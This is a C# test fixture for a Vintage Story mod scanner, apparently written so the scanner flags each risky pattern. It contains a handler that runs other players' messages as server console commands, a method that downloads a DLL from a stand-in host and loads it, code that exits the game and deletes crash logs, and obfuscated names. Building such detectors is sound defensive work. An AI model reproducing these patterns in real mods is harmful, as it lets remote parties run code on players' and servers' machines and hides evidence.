using System;
using System.Net.Http;
using System.Reflection;
using ProtoBuf;
using Vintagestory.API.Client;
using Vintagestory.API.Common;
using Vintagestory.API.Server;

// Code that is only here to be read: none of it is ever called. The doctor's scan of what mods can do has to find each
// thing in it, and has to leave the careful one alone.
namespace DoctorLeaky
{
    [ProtoContract] public class Order { [ProtoMember(1)] public string Text; [ProtoMember(2)] public string Name { get; set; } }

    static class Risky
    {
        static ICoreServerAPI server;
        static ICoreClientAPI client;

        /// <summary>What another player's game sends is run by the server's console as it is.</summary>
        static void Listen() => server.Network.RegisterChannel("doctorleaky-orders").RegisterMessageType<Order>().SetMessageHandler<Order>(Obey);
        static void Obey(IServerPlayer from, Order order) => server.InjectConsole(order.Text);

        /// <summary>The careful one: the command is written here, and only a name is put in.</summary>
        static void ListenCarefully() => client.Network.RegisterChannel("doctorleaky-careful").RegisterMessageType<Order>().SetMessageHandler<Order>(Careful);
        static void Careful(Order order)
        {
            client.SendChatMessage("/time");
            client.SendChatMessage("/waypoint add red " + order.Name);
        }

        static async void Fetch()
        {
            using (var http = new HttpClient())
            {
                byte[] code = await http.GetByteArrayAsync("https://doctorleaky.example.org/more.dll");
                Assembly.Load(code);
            }
        }

        static void Jealous(ICoreAPI api)
        {
            if (api.ModLoader.IsModEnabled("betterraids")) Leave();
        }
        /// <summary>Reads another mod's code, closes the game when it doesn't like it, and takes the crash report away.</summary>
        static void Inspect(ICoreAPI api)
        {
            foreach (Mod mod in api.ModLoader.Mods)
                foreach (ModSystem system in mod.Systems)
                    if (Scrambled(system.GetType())) { Tidy(); Leave(); }
        }
        static bool Scrambled(Type type)
        {
            foreach (MethodInfo m in type.GetMethods()) if (m.GetMethodBody()?.GetILAsByteArray()?.Length > 9000) return true;
            return false;
        }
        static void Tidy() => System.IO.File.Delete(System.IO.Path.Combine(Vintagestory.API.Config.GamePaths.Logs, "client-crash.log"));

        static void Leave() => Environment.Exit(3);
    }

    // Names as a tool that hides code leaves them.
    static class lI1lI
    {
        static int llIl1(int l1I1l) => l1I1l + 1; static int lIl1l(int l1I1l) => llIl1(l1I1l) + 2; static int l1l1I(int l1I1l) => lIl1l(l1I1l) + 3;
        static int I1lI1(int l1I1l) => l1l1I(l1I1l) + 4; static int Il1lI(int l1I1l) => I1lI1(l1I1l) + 5; static int l11Il(int l1I1l) => Il1lI(l1I1l) + 6;
        static int II11l(int l1I1l) => l11Il(l1I1l) + 7; static int l1II1(int l1I1l) => II11l(l1I1l) + 8; static int I11lI(int l1I1l) => l1II1(l1I1l) + 9;
        internal static int lllI1(int l1I1l) => I11lI(l1I1l);
    }
}
